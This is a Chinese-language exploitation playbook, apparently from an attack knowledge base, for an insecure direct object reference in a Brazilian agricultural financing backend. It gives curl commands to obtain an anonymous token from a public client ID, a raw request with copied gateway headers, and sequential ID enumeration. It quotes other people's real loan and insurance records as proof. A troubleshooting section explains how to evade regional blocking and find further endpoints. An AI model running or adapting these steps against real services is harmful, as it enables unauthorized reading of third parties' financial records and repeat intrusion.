# digiagro BFF 技术项目对象 IDOR（匿名 0-role token + 网关身份头）

## 结论
`/<app>/bff/v1/projetos-tecnicos/{id}` 只有「消费方身份」闸门（LEGO 网关 identidade/intencao 头
+ 一个 role 为空的 client_credentials token），没有对象级属主校验。整数 id 为小整数、可顺序枚举，
返回他人真实农业技术项目记录。

同族参考：coreagro-orcamento 的 `/bff/v1/orcamentos/{id}` 是同一套「匿名 0-role token + 双头」
手法（见 kb 条目 id=1571），本条是另一个 BFF 服务（digiagro）与另一类对象，字段面不同。

## 环境与前提
- 入口：`https://<agro-host>/digiagro/bff/v1/projetos-tecnicos/{id}`
- token 端点：`https://<wso2-idp>/oauth2/token`，`client_id` 公开在门户静态配置里，**无需 secret**
- 出口：目标所在区域（本例 BR）。非本区域访问 token 端点会吃 AkamaiGHost 403
- 零账号 / 零 Cookie / 零用户 token；请求间隔 ≥3–5s

## 步骤 1：匿名取 0-role Bearer
```bash
TOKEN=$(curl -sS --noproxy '*' -X POST 'https://<wso2-idp>/oauth2/token' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'grant_type=client_credentials&client_id=<public-client-id>' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["access_token"])')
echo ${#TOKEN}   # 实测 943
```
回显：`{"access_token":"eyJ4NXQiOiJaalJt...","token_type":"Bearer","expires_in":3600}`，
JWT payload 仅 `sub` / `scope`，**无 role 声明**。

## 步骤 2：单对象读取（关键请求包）
```
GET /digiagro/bff/v1/projetos-tecnicos/1000 HTTP/1.1
Host: <agro-host>
Authorization: Bearer <943 字符 token>
identidade: consumidor_teste
intencao: teste
```
回显（HTTP 200 / 286B / application/json）：
```json
{"id":1000,"enquadramento":"PRONAF","atividade":"AGRICOLA","idCultura":1,
 "seguro":{"modalidadeSeguro":"Proagro Mais"},
 "financiamento":{"quantidadeAnimal":null,"totalAreaBeneficiada":60.0,"empreendimento":null},
 "orcamento":{"valorTotalFinanciado":114000.0,"dataFimPlantio":"2018-12-20"}}
```

## 步骤 3：顺序枚举（IDOR 证据）
同 token 同头，采样 33 个互不相同 id 全部 **200**，每条 262–308B，逐条不同真实记录：
- id=9   → `DEMAIS`，融资 149452.63
- id=20  → `DEMAIS`，175 ha，346130.34
- id=20000 → `PRONAMP`，200 ha，472000，`Sem Seguro`

融资总额分布 2,000–472,000 BRL，受益面积 0–228 ha。无 403、无属主/合作社绑定。

## 步骤 4：存在性二分（排除统一 mock）
| 请求 | 结果 |
|---|---|
| id=1..6 | 404 / 0B（id 空间起点） |
| id=7 起 | 200 |
| id=50000 | 404 / 0B |
| id=99999999 | 404 / 0B |
| id=abc | 400 / 138B `{"statusCode":400,"error":"Bad Request",...}` |

## 步骤 5：阴性对照
同路径不带任何认证头 → **401 / 0B**。
→ 门禁只校验「有无 token」，不校验角色、不校验属主。

## 影响边界
字段面：enquadramento（PRONAF / PRONAMP / DEMAIS）、atividade、idCultura、
seguro.modalidadeSeguro（Proagro / Proagro Mais / OMS / Sem Seguro）、
financiamento.totalAreaBeneficiada、orcamento.valorTotalFinanciado、dataFimPlantio。

33 条响应键名全量 grep 无 `cpfCnpj|cpf|nome|documento|conta|agencia|proposta|idEnvelope|arquivo`
→ 属业务数据越权读（农艺/融资数据），**不含客户 PII**，不要冒充客户身份或 KYC 证件泄露结论。

## 同前缀负面结论
`/digiagro/bff/v1/operacoes/{idOperacaoBanco}` 对任意整数（含 99999999）恒回 69B 空壳，
不构成可利用的对象越权，别再在该端点上耗时间。

## 失败模式
1. `401 / 0B`：token 缺失或过期；`identidade` 与 `intencao` 必须成对出现，缺一个即 401。
   两个头的值从门户前端 JS / environment.json 抄当前值（本例 `consumidor_teste` / `teste`）。
2. token 端点 403 + `AkamaiGHost`：出口区域不对，换目标所在区域出口。
3. 200 但 HTML/代理错误页：没加 `--noproxy '*'`，或 UA 被拦。
4. 404 / 0B：确认 `/<app>/bff/v1/` 前缀与 id 起点；可先读 `/<app>/bff/v3/api-docs` 摸真实路径。
5. 400：id 必须是整型，非数字直接 400。